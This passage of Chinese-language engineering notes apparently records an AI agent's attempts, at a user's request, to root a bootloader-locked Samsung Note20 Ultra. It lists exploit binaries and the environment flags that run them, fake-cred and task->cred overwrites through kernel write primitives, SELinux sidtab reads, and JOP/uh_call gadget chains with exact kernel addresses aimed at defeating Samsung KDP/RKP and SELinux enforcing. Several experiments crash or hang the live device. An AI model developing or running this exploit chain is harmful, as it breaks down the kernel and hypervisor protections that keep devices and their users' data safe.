     N9860ZCSDHYD1；不能直接刷跨型号镜像，只能作集成/配置参考。它们仍是完整内核  
     (需刷入，非临时root)，所以与此前“不要安装到内核”的限制相反。
- 现实可行路线：若要继续，只剩 (A) 解锁/刷机→自制 c2q 内核关闭 UH/RKP/KDP并内置  
  SukiSU Nova（最确定）；或 (B) 研究用已有内核写/代码执行能力绕过整个不可用的  
  模块加载路径（需要动态patch代码或自实现loader，高风险且目前无现成项目）。  
  单纯在 stock 上 insmod 专用 kernelsu.ko 在当前 ROM 上基本路死。

# 29. S23U 对照实测（2026-12-20 21:25–21:35）

- 用户提供 wireles debugging 192.168.5.8，adb pair :42011 code，connect :38745 成功。  
  仅一台唯一设备 REDACTED_SERIAL / SM-S9180 / S9180ZCU2AWH1；adb 中 IP 与 mDNS 两条  
  transport 是同一台，不是第二台。
- `uname -a`: 5.15.78-android13-8-967114-abS9180ZCU2AWH1；Android13；SELinux Enforcing。  
  `su -c id`: uid=0 gid=0 `context=u:r:ksu:s0`，`su` 可直接用无需弹窗。
- `/proc/modules` 第一行 `kernelsu 548864 4 - Live 0x... (OE)`；/sys/module/kernelsu  
  不存在并不代表没载入，SukiSU late-load 会删 kobject。Mgr 包是 `com.sukisu.ultra`  
  v4.3.0-r2 (41150)，另装 com.resukisu.resukisu v4.2.0-rc3、ksunext3.4.0、  
  me.weishu.kernelsu samsung-v2.2、io.github.rootmygalaxy.s23ultra0.2.36 等。
- `su -c zcat /proc/config.gz`:
  - `# CONFIG_MODULE_SIG_FORCE is not set` ← **关键**，允许 unsigned module  
    (`CONFIG_MODULE_SIG=y`, `CONFIG_MODULE_SIG_PROTECT=y`, `CONFIG_MODULE_SIG_ALL=y`  
    SHA1，但不强制);
  - `CONFIG_KDP_CRED=y`, `CONFIG_KDP_NS=y`, `CONFIG_RKP=y`, `CONFIG_SECURITY_DEFEX=y`  
    都有，所以这些本身不阻止 late-load/运行；
  - `CONFIG_KPROBES=y`, `CONFIG_KALLSYMS_ALL=y`, `CONFIG_SECURITY_SELINUX_DEVELOP=y`;
  - **grep UH_LKM 无输出（本内核没有 CONFIG_UH_LKM_BLOCK 这个限制）**。
- `/proc/sys/kernel/tainted=12804` (含 O/E unsigned/out-of-tree module)，/proc/modules  
  kernelsu 标志 `(OE)`，dmesg 大量 `KernelSU: Samsung KDP credential install`，  
  `ksud 4.3.0-r2 (uapi:6)`。这证实 S23U 是 unsigned late-loaded kernelsu.ko。
- 所以之前的说法应精确为：**不是 Samsung 5/6 都不能加载**；只有 Note20U 这个固件  
  配置同时开了 MODULE_SIG_FORCE+UH_LKM_BLOCK 被硬堵。S23U 能成功正因为其配置  
  MODULE_SIG_FORCE=n 且没有 UH_LKM_BLOCK。
- inspect 脚本: `kernelwork/inspect_s23u.py` (basic/files/more/proc/logs/dmesg)。

## 29.1 第二台 S23U（用户 21:35 提供 192.168.5.7）

- pair :38767，connect :37843 成功；设备 REDACTED_SERIAL / SM-S9180 /  
  Android14 fingerprint S9180ZCS5CXL2；uname `5.15.148-android13-8-1837467-abS9180ZCS5CXL2`。
- `su -c id` = uid0 `context=u:r:ksu:s0`，SELinux Enforcing。
- `/proc/modules`: `kernelsu 221184 0 - Live ... (OE)`；tainted=12804；modules_disabled=0。
- `/proc/config.gz`: 同样 `# CONFIG_MODULE_SIG_FORCE is not set`、`CONFIG_MODULE_SIG_PROTECT=y`、  
  `CONFIG_KPROBES=y`、`CONFIG_KDP_CRED=y`，无 UH_LKM_BLOCK 输出。
- 已装管理器只有 me.weishu.kernelsu（versionCode32601），ksud 3.3.0 uapi2。
- 结论与第一台一致：两台 S23U 均通过允许 unsigned late-load 的厂商配置成功；  
  RKP/KDP_CRED本身并不阻止加载。Note20U stock 的 MODULE_SIG_FORCE + UH_LKM_BLOCK  
  （且KPROBES未启用）才是差异。

# 30. 纯内存绕过方向可行性复查（2026-12-20 21:38–）

按用户要求试/评估 stock Note20U 的内核注入绕过。没有做会造成不可恢复状态的刷机。

- Note20U 当前 bootloader 锁死：`ro.boot.flash.locked=1`,  
  `ro.boot.vbmeta.device_state=locked`, `ro.boot.verifiedbootstate=green`。  
  当前不能直接刷 unsigned custom kernel；OEM unlock 未确认。
- 当前内核也不是缺少KPROBES这么简单：`CONFIG_MODULE_SIG_FORCE=y`,  
  `CONFIG_UH_LKM_BLOCK=y`, `CONFIG_KEXEC` 未设，KPROBES未设。
- 反汇编确认 `__arm64_sys_init_module`=link `0xffffff80081986c4..88a8`、  
  `__arm64_sys_finit_module`=link `0xffffff80081988ac..89dc` 很小，只有复制/读取  
  ELF、may_init_module、ELF头/段表尺寸检查与 UH 拒绝分支；未调用 load_module，  
  也未见 mod_verify_sig 调用。
- 合成 vmlinux.elf 中 `load_module` / `module_sig_check` 无符号；raw 中  
  "Unknown symbol"/"no symbol version for"/"disagrees about version of symbol"/  
  "module verification failed"/"loading out-of-tree module taints kernel"/  
  "module: overflow in relocation" 等常规模块加载器字符串全部计数0；  
  但 UH 拒绝字符串计数1。说明编译器已将不可达的标准 loader 成功路径删除，  
  不是只读/签名检查一个分支可翻转。
- 现有 GhostLock 仅提供：futex pointer-write 到数据/伪造对象、fake cred/workqueue  
  UMH 等调用原语；没有已实现的“任意字节写入可执行内核页”或 kexec/kprobe/eBPF JIT  
  路径（CONFIG_BPF_JIT 未设）。`Prim::write_link` layout0/1 是单 qword 指针写(带寄生写)，  
  layout2 是清零 qword；不能恢复被删除的 load_module 机器码。
- 因此纯内存要成功须自研 in-kernel loader/代码注入，等同把编译好的完整模块 loader  
  及其重定位、符号解析、内存权限逻辑注进内核，再绕过 KDP/RKP。没有找到 N9860  
  现成参考；继续在 living device 上盲试会高概率复位/panic，未执行。
- 建议：如果固件/用户允许解锁后刷自编 disabling-UH/KDP/SIG_FORCE 内核，这是已知  
  可行路线；在 BL locked stock 约束下目前无已完成 bypass。

# 31. 尝试提升 SELinux 域到 init（2026-12-20 22:03–22:17）

- 在 main.cpp 加 WQINIT=1：WQCRED 伪造 uid0 cred 时不再填 SID_SHELL，而先通过  
  kernel read 原语找 pid1 task → task->cred(0x7f8) → cred->security(0x78)  
  → task_security_struct.sid (offset4) 替换 tsec.osid/sid。
- 用 exact headers 编译 offset probe 得到纠正：task_struct.tasks=0x540  
  (之前源码 ROOT 分支的 0x56c 是错的), pid=0x640, tgid=0x644,  
  cred=0x7f8, real_cred=0x7f0, cred.security=0x78, sizeof task=0xf40。
- 实测 WQINIT 找到 pid1: `[initsid] depth=0 task=0xffffffc0103a8000 tgid=1`。  
  但下一步读 pid1 cred / security 时内核在 write_link slot18 consumer 中崩溃，  
  设备约40s后自动重启。改为 shift-safe rkS 读取仍在同处崩溃。可能是 Samsung  
  KDP_CRED/RKP 保护 pid1 cred 或该 task 布局不可经 read_link 原语触碰；  
  **未取得 init SID，未提升域成功**。


- 编译产物 `note20u/dby-n9860/dby_wqroot_init`（WQINIT=1 时启用）。  
  测试后设备已重启回稳定 stock 状态（无临时 root）。
- 下一步若要继续：不能直接读 pid1 cred；可考虑通过 kernel 函数  
  security_secctx_to_secid("u:r:init:s0",...) 或找到未受KDP保护的 SID 数值表，  
  或直接借 kernel call 让 cred SID 变成 init。仍待研究。

## 31.1 继续尝试（22:20–22:27）

- 进一步校正：正确 `task_struct.tasks=0x540`，pid1 就在 init_task.tasks.next  
  (`depth=0 -> 0xffffffc0103a8000`, tgid=1)。
- 纯 rkS 读取在 pid1 cred 指针处崩，因为 rkS(a) 的寄生写落在 a-8：  
  对 cred 字段 a=task+0x7f8 会写坏 real_cred(task+0x7f0)。改用 rkD 读  
  `pid1task+0x7f8`（只覆盖 task+0x800 = comm 开头，较无害）：  
  成功过了这个点，随后在读取 `cred->security`（cred+0x78）时崩。  
  日志最后 PAYLOAD=cred+0x78 附近的 rkS 目标；因此读 cred 指针成功但  
  **读取 KDP_CRED 保护的 cred/security 内容阶段崩溃**。
- 最新 WQINIT 中间版仍 `dby_wqroot_init`；每次崩溃后设备约60–90s自动重启恢复。  
  未完成 init 域切换。下一步应避开 cred 内存，改找 SID 数字表/调用内核转换函数。

## 31.2 proc attr 路线测试（22:33+）

- 重启后正常 WQCRED 重新取得 `u:r:shell:s0` uid0 shell。
- 从 root shell 测试 SELinux proc attr：  
  `echo -n u:r:init:s0 > /proc/self/attr/fscreate` 返回 W=1（写失败/被拒）；  
  `... > /proc/self/attr/current` 返回 W2=1，current 仍 shell。  
  所以不能借 procfs attr 让内核做 context→sid 转换后写进我们的 fake cred。
- 接下来只剩 kernel API `security_secctx_to_secid` 调用或直接读取 sidtab/其他未受  
  KDP 保护的 SID 来源；纯用户/raw-read 路已证明不行。

## 31.3 sidtab 诊断（22:35+）

- 给 dby_wqroot_init 加 WQSIDTAB=1（读取 selinux_ss 和 sidtab 前几项后 pause）。
- 实测（boot slide 0x1b8000）：
  ```text
  [sidtab] selinux_ss=0xffffff800b5c1f00 q0=0xffffffc28e3be000 q1=ffffff800b495358
  [sidtab] sidtab+0x0=0xffffffc022a6d000
  ```
  q0 是运行时 `sidtab` 指针；`selinux_state.ss`的 `selinux_ss.sidtab` 字段可达，  
  KDP_CRED 不拦 selinux_ss 本身。随后读 sidtab+8 时因 rkD 寄生写覆盖  
  sidtab+16 的 root 指针崩溃重启。**已拿到 sidtab 运行时指针，下一步需只读安全  
  的遍历方式（不能对 sidtab 连续 rkD，需 rkS/规避原语污染），从 SIDTAB 条目解出  
  init 的数值 SID。** 目前仍未成功切域，设备重启恢复 stock。

## 31.4 更正：adb 掉线不等于设备重启

- 用户指出最近两轮设备没有重启。现场复核：`/proc/uptime=331.11` 秒，  
  boot_id=`affce96a-93b0-4fc7-8d9c-4e05b091016b`，adb USB transport_id=27；  
  与上一轮相同。确实不是新 boot。此前把 adb 消失几十秒再回来误判成自动重启。
- 因此“读 pid1 cred->security / 连续 rkD sidtab 造成 KDP panic 并重启”的归因  
  不成立或至少未证实。更可能是内核 Oops 只终止了出错任务/系统短暂卡顿，或  
  write_link 寄生写污染字段后导致进程异常，内核没有重启。
- 后续判断状态必须比较 boot_id+uptime，不能只看 adb disconnected/reconnected。  
  是否真有 KDP 保护这些地址仍需验证；“已恢复 clean boot/无残留 root”也不可靠。
- 随后主动执行一次 `adb shell reboot` 并轮询验证：旧 boot_id affce96a…，  
  新 boot_id `8a278de6-487a-48e8-ba21-57507abc8caf`、uptime≈30s。这次是真实重启。  
  之后才开始新一轮干净实验。

## 31.5 configfs ARW 只读自检（23:35–00:01）

- 修改 carrier.cpp 加 CARRIER_READONLY=1：carrier_selfcheck 跳过 configfs_write_once，  
  仅 open_ashmem + configfs_read_once 读原 scratch 区域。编译出 dby_carrier_ro 并推送。
- 在确认的新 boot `0f05eb58-9f82-4200-88bd-846155ba133f`（uptime~94s）上执行  
  `CARRIER=1 CARRIER_READONLY=1 SKIP_ADDR_GUARD=1 DELTA=50000 ./dby_carrier_ro`。
- 日志到 `[carrier] child forked`、`[DBY] write_p ... SLOT=0`、`write_p 结束`后 adb 失联；  
  尚未看到 child 的 selfcheck/read 结果。说明只读化并没解决：劫持 ashmem_misc.fops  
  后 open/后续阶段仍使系统失联。**configfs ARW 作为安全只读通道判定不可用。**
- 用户手动重启后恢复：adb USB transport_id=32，uptime≈1176s，  
  boot_id=`c688624d-4dd1-40ca-b39a-5f0f0e0f8284`。当前无临时 root 实验运行。
- 纯内存域提升路线暂停，避免继续让设备失联；可用成果仍是 shell-domain 临时 root。

## 31.6 WQSID=1（SECINITSID_KERNEL）实验

- main.cpp 加 WQSID 环境变量数字覆盖 SID_TARGET；编译 dby_wqroot_sid。
- 在 boot c688624d… 上运行 `WQSID=1 WQROOT=1 WQPIPE=1 WQCRED=1 SKIP_ADDR_GUARD=1 DELTA=50000`。
- 日志确认 `[wqsid] manual SID_TARGET=0x1`；WQCRED 仍成功安装并执行  
  commit_creds/UMH，但 `retval2=-13 pid2=12775`，/system/bin/sh exec 仍 EACCES；  
  rootcmd 无法连接（只有 bridge accept 在等）。未获得 root shell。
- 说明直接填固定初始 SID 1 不可用（或 kernel domain 不允许 exec 该 shell）。  
  是否确实继承了 u:r:kernel:s0 尚未用 WQCHILD 诊断验证；当前同一 boot 仍残留  
  dby_wqroot_sid wait socket，adb 仍在线但 reboot 请求未立即生效。
- 用户重启后 boot_id=`0b6f4eeb-d7b1-438a-89c8-ca72cf0673a2`。重跑  
  `WQSID=1 WQCHILD=1`：`retval2=0 pid2=0`（child 卡在 pre-exec msleep，  
  /system/bin/sh 未 exec），可看到新的 D-state kworker/0:2 (pid11766)  
  上下文 `u:r:kernel:s0`，证明 WQSID=1 的 UMH 子进程处于 kernel 域。  
  正常 `WQSID=1` 无 WQCHILD 时 exec /system/bin/sh 返回 -13/no shell。  
  结论：kernel 域预执行可用但无法执行普通 shell；仍不能靠它 setenforce。

## 31.7 WQDIRECT：直接把当前 task 的 cred/real_cred 指向 fake cred（失败）

- 新增 WQDIRECT：在 WQCRED 已拿到 PVu 后，不跑 workqueue；构造干净 fake cred  
  （usage=4,uid0,caps=0x3fffffffff,security=PVu+0x180,SID=1,user/user_ns/group_info）;  
  然后尝试 `write_link_direct(mytask+0x7f8-slide,PVu,1)` 修改当前线程 cred，  
  再改 real_cred，每步修复 PVu+8 的寄生写。目标是不 exec，直接用 kernel SID 写  
  /sys/fs/selinux/enforce。
- 编译 `note20u/dby-n9860/dby_wqdirect` 并在新 boot ca86c953… 运行  
  `WQDIRECT=1 WQSID=1 ...`。日志：
  ```text
  [direct] before: uid=2000 euid=2000
  [direct] mytask=0xffffffc05fe2bd00 fakecred=0xffffffc0626ee000 sid=0x1
  [write_p] ... SLOT=20 VICTIM=ffffffc05fe2c4f8 PAYLOAD=ffffffc0626ee000 LAYOUT=1
  [DBY] v-ucp=480
  [DBY] w_done, before consumer
  ```
  之后 adb 失联约40s，恢复后 boot_id 变为 e01db095…、uptime≈50s，说明这次确实  
  重启/恢复了（boot_id 改变）。**直接改当前 task->cred 指针未成功，卡在第一笔  
  write_link 的 consumer 前**。可能是 KDP 对 task cred 指针写保护/立即检查导致，  
  尚未有日志栈证据。
- 至此路线2失败；“直接改当前进程 cred 到 kernel SID”不可用。剩余只有多参数  
  内核调用 RKP KDP_X60/ROP，或自制内核/新漏洞。

# 32. 域提升/关 SELinux 交接（截至 2026-12-21 18:34）

## 32.1 目标与结果

- 目标：在 Note20U（SM-N9860/c2q，kernel 4.19.113-964403，Android 13，  
  security patch 2025-03）stock、BL locked 条件下，把现有 GhostLock  
  `uid=0/u:r:shell:s0` 提升到更高 SELinux 域（init/su）或把 SELinux 置 permissive。
- **结果：尚未成功。** 没有拿到 `u:r:init:s0`/`u:r:su:s0`，没有成功写  
  `/data/adb`，没有 `setenforce 0`，没有给其他 App 授权。
- 现有确定可用成果只有 CLI 临时 root：adb shell UID 启动 `dby_wqroot_ksu`  
  → `WQROOT=1 WQPIPE=1 WQCRED=1 SKIP_ADDR_GUARD=1 DELTA=50000`  
  → TCP 31556（`rootcmd.ps1`）→ `uid=0/context=u:r:shell:s0`。  
  GhostRoot App 的界面/APK 已构建安装，但 App 自己发起 exploit 未稳定跑通。

## 32.2 已证实的结论

- 普通 App UID 不能读 tracefs/perf_event_open；用 Shizuku uid2000 启动 exploit  
  可完成 KASLR leak，曾经走到 write primitive 但未稳定产出 root。
- SELinux enforcement 是 Samsung 改造过的全局：  
  `int selinux_enforcing __kdp_ro`；`enforcing_enabled()` 直接读它，  
  `enforcing_set()` 通过 `uh_call(UH_APP_RKP, RKP_KDP_X60, &selinux_enforcing, value, 0,0)`。  
  **写 `selinux_state.enforcing` 无效**。直接零写 `selinux_enforcing` 或  
  `selinux_enforcing_boot` 会卡死，不可再用。
- 正常 shell 域 root 的 `/proc/self/attr/current`、`/proc/self/attr/fscreate`  
  写 `u:r:init:s0` 被拒（返回1）；`/proc/kcore`、`/dev/mem`、`/dev/kmem` 不存在；  
  uid0 下 `/proc/kallsyms` 仍 Permission denied。
- WQSID=1（固定 SECINITSID_KERNEL=1）的 WQCRED/UMH 子进程在 pre-exec 阶段  
  确实是 `u:r:kernel:s0`（WQCHILD=1 可看到 D-state kworker/0:2），但正常 exec  
  `/system/bin/sh` 返回 -13(EACCES)，无法得到 shell。因此该路线不能直接用。
- WQDIRECT（把当前 task 的 cred/real_cred 直接改成共享 fake cred，期望当前  
  uid2000 进程不 exec 即成为 kernel SID 去写 enforce）：第一笔  
  `write_link_direct(mytask+0x7f8-slide, PVu,1)` 后卡死并失联，失败。
- configfs ARW：即使 `CARRIER_READONLY=1` 跳过写入，只做 fops 劫持即可让系统  
  失联（日志停 `[carrier] child forked`/write_p 结束）；不可作为安全读通道。
- pid1 cred / sidtab 尝试（§31 前段）：曾最多读到 pid1 task 指针和 cred 指针，  
  读 cred->security 或连续读 sidtab 时卡死/失联。**当时把 adb 掉线误判为 KDP  
  panic 自动重启，后经用户指出并核对 boot_id 更正；这些地址是否被 KDP 保护、  
  以及实际是 Oops 还是挂起，均未证实。**
- 规则：判断重启必须比较 `/proc/sys/kernel/random/boot_id` + uptime，  
  不能凭 adb disconnected/reconnected；新的设备实验应重启到确认的新 boot_id。

## 32.3 最后一条路线的离线分析（未上机）

- 用户选择了“多参数内核调用 RKP KDP_X60 关闭 enforcing”路线。
- `uh_call` 符号 link=`0xffffff80080a5754`，原型：  
  `int uh_call(u64 app_id,u64 cmd,u64 arg0,u64 arg1,u64 arg2,u64 arg3)`。  
  目标参数：x0=`UH_APP_RKP=0xc300c002`，x1=`RKP_KDP_X60=0x60`，  
  x2=`0xffffff800a4df200+slide`（\&selinux_enforcing），x3=x4=x5=0。
- 反汇编 `process_one_work` link `0xffffff80080df304`..`0xffffff80080df764`：  
  work callback 调用只有 x0 确定 = work 指针（我们的 PVu），x1..x5 不可控；  
  callback 经过 `jopp_springboard_blr_x8`。
- 内核配置：`CONFIG_ARM64_PAN=y`, `CONFIG_STRICT_KERNEL_RWX=y`,  
  `CONFIG_STACKPROTECTOR_STRONG=y`, SHADOW_CALL_STACK 关闭，存在 `x17`  
  PAC 风格 `eor x30,x16,x17; ret` 返回序列。`ROPgadget` 扫 vmlinux 的结果：  
  `kernelwork/rop_all.txt`（约105MB）；`kernelwork/rop_mov_ret.txt`。尚未找到  
  简单 `mov sp,x0; ret` / `ldr x30,[x0]; ret` / `ldp x29,x30,[x0]; ret`；  
  未找到简单 x0 加载 x1..x5+间接跳转的多参数 dispatch gadget。需要继续找  
  可用的 JOP/ops dispatcher 或带 PAC 处理的 ROP，或者放弃此路。
- 路线状态：只有离线 gadget 侦察，**没有新增可运行 payload、没有新上机**。

## 32.4 源码改动与构建产物（均位于 note20u/dby-n9860）

- `main.cpp` 保留实验 env：WQSID（数字覆盖 SID_TARGET）、WQSIDTAB、WQINIT、  
  WQDIRECT，以及原有 WQCHILD/WQHOLD 等诊断。WQDIRECT 分支在 WQCRED 构造共享页处。
- `carrier.cpp` 增加 `CARRIER_READONLY`（已验证仍失联，路线废弃）。
- 已编译实验二进制：`dby_wqroot_init`（WQINIT/WQSIDTAB）、`dby_wqroot_sid`  
  （WQSID）、`dby_wqdirect`（WQDIRECT）、`dby_carrier_ro`。
- 原稳定 CLI：`dby_wqroot_ksu`；连接辅助：工作区根 `rootcmd.ps1`；  
  其它已有 APK/说明：`deliverables/`、`rootmanager/`。
- 原生编译命令（workdir dby-n9860，NDK clang++）：  
  `aarch64-linux-android35-clang++.cmd -static -O2 -std=c++20 -pthread -I. -include compat.h main.cpp init_addrs.cpp tools.cpp carrier.cpp spray.cpp prim/prim.cpp prim/misc.cpp signal/setup_sig.cpp signal/sig_handler.cpp kslide.cpp -o <out>`
- 新增的 offset probe 在 `kernelwork/offsets/off.c`，其编译值：  
  task_struct.tasks=0x540,pid=0x640,tgid=0x644,cred=0x7f8,real_cred=0x7f0,  
  cred.security=0x78,sizeof(task_struct)=0xf40（与旧代码曾写的 tasks=0x56c 不同）。
- 最近一次设备观察：WQDIRECT 失联后恢复，boot_id  
  `e01db095-7b95-4b03-a3d1-1f9ca5c2d3ac`。此后约18小时只做离线分析，未再  
  操作设备；当前是否仍为该 boot/有无 root 需重新查。ADB 路径：  
  `C:\Users\SuperUser\Downloads\S9180-临时Root-便携包\bundle\adb\adb.exe`，serial REDACTED_SERIAL。

## 32.5 建议的下一步/止损

- 不要再直接写 selinux_enforcing/\_boot、不要再用 rkD/rkS 连续扫 sidtab、  
  不要再跑 configfs fops carrier：均已有失败记录。
- 如果继续路线1：目标是找 x0(struct*)->加载多个参数->调用 uh_call 的 JOP gadget，  
  或能构造 PAC/ROP 的路径；需要同时考虑调用后不要崩机。可先离线完成，切勿盲跑。
- 若目的只是日常可用 root：现有 shell-domain CLI 临时 root 可用；  
  完整 SukiSU/给 App 授权需解锁刷关闭 UH/KDP/RKP/SIG_FORCE 的自制内核，或新漏洞。
- 不要信任早期“自动重启/KDP确证”等表述；以本文件 §32 和 boot_id 复核结果为准。

# 33. 全量反汇编复核：推翻"无 dispatcher"结论（2026-12-21 19:00，仅离线）

> 本节全部为离线静态分析（vmlinux.elf 全量 `llvm-objdump -d` → `kernelwork/disasm_body.txt`，  
> 9,547,842 行），**未上机、未验证运行效果**。设备状态仅查读：boot_id 仍 `e01db095…`、  
> uptime≈66009s、uid=2000、Enforcing、无残留 root，与 §32.4 一致。

## 33.1 结论先行：§32.3 / EVIDENCE-AUDIT U2 需要更正

- §32.3 与审计文档 U2 称"未找到 x0 加载 x1..x5 + 间接跳转的多参数 dispatch gadget"。  
  该结论基于 `ROPgadget` 输出（`rop_all.txt` / `rop_mov_ret.txt`）。**ROPgadget 默认不以  
  `blr`/`br` 作为 gadget 终止符，因此系统性漏掉了本项目真正需要的 JOPP 调度器。**
- 改用全量 objdump 后确认：`0xbe7bad` JOPP magic 共 69,591 处；**带 magic 且  
  `ldr xN,[x0…]` 取函数指针、再 `bl jopp_springboard_blr_x8` 的函数有 1,374 个**，  
  其中 6 个同时从 `[x0+off]` 加载 x1/x2。§32.3 的"无 dispatcher"不成立。

## 33.2 uh_call 的真实调用契约（关键）

- `uh_call` = `0xffffff80080a5754`，是纯 SMC 包装：`stp x1,x0`…`stp xzr,x30` 共  
  16 组压栈 → `smc #0` → `cmp x0,#1` → 对称弹栈 → `d65f03c0 ret`。  
  **收尾是裸 `ret`，无 `eor x30,x16,x17` PAC 链**，比 §32.3 估计的更适合做 JOP 尾。
- `uh_call` 自身 `x0-4` 处是 `ret`（`0xffffff80080a5750`），**没有 JOPP magic**，  
  所以不能直接把 `work->func` 设成 `uh_call` —— 这正是 §32.3 卡住的根因。  
  但**经由带 magic 的包装函数即可**（下面 33.4）。
- 全量共 160 处直接 `bl uh_call`，全部位于带 magic 的函数内。用 cmd 分类：  
  `0x5`(49)、`0x54`(18)、`0x4`(17)、`0x44`(16)、`0x3`(10)…、`0x55`(3)、`0x60`(3)。
- cmd=`0x60`（RKP_KDP_X60，关 enforcing 用）恰好 3 处：
  - `sel_write_enforce@0xffffff8008514614`，magic 在 `0xffffff8008514610`；  
    调用点 `0xffffff80085147ac`：`w0=0xc300c002, w1=0x60, x2=x22=&selinux_enforcing,
    x3=(val!=0), x4=x5=0`。**与 §32.3 的目标参数完全一致，且函数带 magic。**  
    但入口有 `sscanf("%d")` + `avc_has_perm(SETENFORCE)` 门，shell 域会被拒，不能直接当一跳。
  - `security_load_policy@0xffffff800852373c`（call@0xffffff8008523984，x3=1）。
  - `selinux_init@0xffffff800a636214`（call@0xffffff800a6362b8，x3=boot 变量）。

## 33.3 新发现的最佳一跳原语：rkp_set_data（cmd 0x55）

- `rkp_set_data@0xffffff8008306de4`，**magic 在 `0xffffff8008306de0`（已核）**。  
  完整函数：
  ```
  w8=0xc002; w9=0x55; movk w8,#0xc300,lsl#16
  x2=x0; x3=x1; x0=x8; x1=x9; x4=xzr; x5=xzr; bl uh_call
  ```
  即 `rkp_set_data(arg0, arg1)` → `uh_call(0xc300c002, 0x55, arg0, arg1, 0, 0)`，  
  **把调用者的 x0/x1 原样透传为 uh_call 的 arg0/arg1**。同类还有  
  `rkp_set_mnt_root_sb`(cmd 0x53)、`rkp_assign_mnt_flags`(0x54)、`rkp_init_ns`(0x52)。
- 语义推断（中置信，未动态验证）：cmd `0x55` 是通用"RKP 保护数据写入"，  
  arg0=目标地址、arg1=值。若成立，则 `rkp_set_data(&selinux_enforcing, 0)` 即可关 enforcing，  
  比 §32.3 自造 6 参数 ROP 链简单一个数量级。**待上机验证 cmd 0x55 对 selinux_enforcing 是否生效。**
- 直接映射别名（`kaslr_slide=PAD_OFFSET=0x40181e0000`，见 const.h）：  
  `uh_call → 0xffffffc020285754`，`selinux_enforcing → 0xffffffc0226bf200`。

## 33.4 JOPP 调度器实例（替代 ROP）

- 目标：让 `work->func` 指向带 magic 的调度器，`x0` = 我们控制的共享页 PVu，  
  由调度器从 PVu 内取出 x0/x1/函数指针再 `bl jopp_springboard_blr_x8`。
- 已核实候选：
  - `cpuidle_state_show@0xffffff8008e8b38c`（magic@0xffffff8008e8b388）：  
    `ldr x8,[x1,#0x10]; ldp x0,x1,[x0,#-0x38]; bl springboard_blr_x8` —  
    正是 §32.3 想要的"从 [x0+off] 装载 x0/x1 再间接调用"。
  - `drm_simple_kms_crtc_enable@0xffffff80087defe4`（magic@0xffffff80087defe0）：  
    `x8=[[x0+0xd38]+8]; x1=[x0+0x6d0]; x2=[x0+0xc90]; bl springboard_blr_x8`。
  - `special_mapping_fault@0xffffff80082902a4`：`x1=[x0]; x2=x0; x8=[[x1+0x90]+0x10]; bl springboard`。
- springboard 本体 `0xffffff800999563c`：`stp x16,xzr` → `ldur w16,[x8,#-4]` 校验  
  `0xbe700000/0x0bad` → `br x8`。**故一切间接目标都必须带 magic**，`uh_call` 不行，  
  `rkp_set_data`/`sel_write_enforce` 可以。

## 33.5 待验证的下一步（按顺序，均先离线）

1. **优先**：验证 cmd `0x55` 能否写 `selinux_enforcing`。若可，构造  
   `work->func = rkp_set_data`，`x0 = &selinux_enforcing`（直映射别名），`x1 = 0`；  
   需解决 callback 现场 x1 不可控 → 用 33.4 调度器从 PVu 装载 x0/x1。
2. 若 0x55 无效：走 `sel_write_enforce` 的 `0xffffff8008514744` 之后片段  
   （跳过 avc_has_perm 门），用 33.4 调度器喂 x22/x29/x23，需离线核对栈帧。
3. 上机前必须：确认新 boot_id、无残留 root；每次记录 boot_id+uptime（§32.2 规则）。
4. 不要再用 ROPgadget 的"无 gadget"结论指导决策；以全量 objdump 为准。

# 34. 源码级证伪：X55/X60 都不能写 selinux_enforcing（2026-12-21 19:30）

> 用户授权"可离线可上机"。本节以**内核源码树 + 公开 EL3 逆向资料**为主，  
> 只读上机查了一次状态。结论&#x662F;**§33.3 的核心假设错误、§33.5 的下一步路线作废**。

## 34.1 决定性证据：EL3 端每个 KDP 命令有独立白名单

公开资料（安全客《三星 RKP 深度剖析(八)》给出 hypervisor 端 C 代码，与  
BlackHat US17 Shen《Defeating Samsung KNOX》）确认 KDP 命令不是通用内存写，  
而是 EL3 分派到**专用 handler**、各自校验参数：

- **X55 = `rkp_ns_set_data`**（不是通用 set_data！）：
  ```c
  void rkp_ns_set_data(saved_regs_t* regs){
      vfsmnt = rkp_get_pa(regs->x2);          // arg0 被当作 vfsmount
      if (!chk_invalid_ns(vfsmnt))            // 必须是 physmap 标记为 NS 的合法 vfsmount
          *(vfsmnt + 8*rkp_cred->DATA_VFSMNT_OFFSET) = regs->x3;  // 只写 vfsmount 内固定偏移
  }
  ```
  内核侧原型 `rkp_set_data(struct vfsmount *mnt, void *data)`。反汇编复核：  
  全部 4 处 `cmd=0x55` 都在 `vfs_kern_mount`/`alloc_vfsmnt`/`clone_mnt`，arg0=`vfsmount+0x20`。  
  **传 `&selinux_enforcing` 会被 `chk_invalid_ns` 拒绝。§33.3 "0x55 通用写"证伪。**
- **X60 = `rkp_selinux_initialized`**，EL3：
  ```c
  ss_initialized_va = regs->x2; value = regs->x3;
  ss_initialized = rkp_get_pa(ss_initialized_va);
  if (ss_initialized_va < SRODATA || ss_initialized_va > ERODATA) violation;
  else if (ss_initialized == rkp_cred->SS_INITIALIZED_VA) { if(value==1) *..=1; else violation; }
  else if (ss_initialized == rkp_cred->SELINUX) {
      if (value == 1 || *ss_initialized != 1) *ss_initialized = value;  // 允许
      else violation("RKP_cef38ae5");                                   // value=0 且当前=1 → 拒绝
  } else violation;
  ```
  即 `&selinux_enforcing` 虽在白名单（`rkp_cred->SELINUX`），但**当前 enforcing=1 时  
  写 0 会触发 policy_violation**。这解释了 §3/§32 里"直接写 selinux_enforcing 卡死"。
- 同类：`X52 init_ns`、`X53 set_mnt_root_sb`、`X54 set_flags` 均带 `chk_invalid_ns`；  
  `X56 populate_sb` 只写预定义 sb 指针。KDP 整体是"受限能力调用"，非任意写。

## 34.2 对现有路线的影响

- **§33.5 步骤 1（X55 关 enforcing）作废**：X55 写不了 selinux_enforcing。
- **§33.5 步骤 2（借 sel_write_enforce 片段）作废**：X60 在当前 enforcing=1 时  
  不允许写 0；`sel_write_enforce` 正常路径本就走 X60（见下方完整反汇编），  
  它读 `/sys/fs/selinux/enforce` 传入 `val`，经 `cset w3,ne` → X60 的 value，  
  value=0 同样被 EL3 拒绝。"跳过 avc 门"并不能绕过 EL3 的 value 检查。
- `sel_write_enforce@0xffffff8008514614` 完整栈帧（已核）：  
  `0xffffff80085146f4` 是 `avc_has_perm` 门；`0xffffff8008514744` 起是  
  audit_log + 构造 `uh_call(0xc300c002,0x60,x22=&selinux_enforcing,(val!=0),0,0)`，  
  关键调用点 `0xffffff80085147ac`。函数 magic 只在入口 `0xffffff8008514610`，  
  中间片段无 magic，不能作 `jopp_springboard_blr` 目标（springboard 校验 `[x8-4]`）。
